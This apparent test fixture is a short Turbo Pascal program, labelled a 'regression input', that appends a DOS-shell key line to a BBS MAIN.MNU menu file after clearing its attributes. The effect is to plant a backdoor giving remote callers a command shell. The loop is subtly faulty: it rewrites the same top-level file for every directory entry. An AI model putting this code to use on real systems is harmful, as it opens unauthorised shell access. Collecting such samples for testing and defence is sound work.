{ Regression input: a DOS-shell key appended to a BBS menu in each directory. }
program MenuKeyDrop;
uses DOS;
var
  Info : SearchRec;
  F    : Text;

procedure Drop (Path : String);
begin
  Findfirst (Path + '\*.*',$10,Info);
  while DOSError = 0 do
  begin
    Assign (F, Path + '\MAIN.MNU');
    Setfattr (F,$20);
    Append (F);
    Writeln (F,'D-');
    Close (F);
    Findnext (Info);
  end;
end;

begin
  Drop ('C:');
end.
